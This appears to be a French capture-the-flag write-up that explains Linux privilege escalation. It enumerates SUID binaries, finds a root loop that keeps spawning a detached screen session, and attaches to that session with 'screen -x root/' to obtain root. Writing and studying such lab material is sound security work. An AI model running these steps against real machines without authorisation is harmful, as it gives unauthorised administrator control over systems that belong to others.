---
icon: id-card
---

# SUID (screen) - Élévation de privilèges Linux

#### Identification du binaire SUID

Nous allons chercher les fichiers ayant le bit SUID activé sur le système en utilisant la commande suivante :

```bash
find / -perm -4000 2>/dev/null
```

<figure><img src="../../.gitbook/assets/image (930).png" alt=""><figcaption></figcaption></figure>

#### Analyse des processus Screen

Pour examiner les processus liés à Screen en cours d'exécution, nous utilisons la commande suivante :

```bash
ps -aux | grep "screen"
```

<div data-full-width="true"><figure><img src="../../.gitbook/assets/image (931).png" alt=""><figcaption></figcaption></figure></div>

Nous trouvons le processus suivant en cours d'exécution :

{% code overflow="wrap" %}
```bash
/bin/sh -c while true;do sleep 1;find /var/run/screen/S-root/ -empty -exec screen -dmS root \;; done
```
{% endcode %}

Le processus ci-dessus montre que Screen est configuré pour créer une session root si le dossier `/var/run/screen/S-root/` est vide. Grâce à cette configuration, nous pouvons exploiter Screen pour obtenir un accès root.

```bash
screen -x root/
```

### Flag root.txt :)

Après avoir accédé à la session Screen en tant que root, vous avez désormais les privilèges administrateur.

<figure><img src="../../.gitbook/assets/image (932).png" alt=""><figcaption></figcaption></figure>
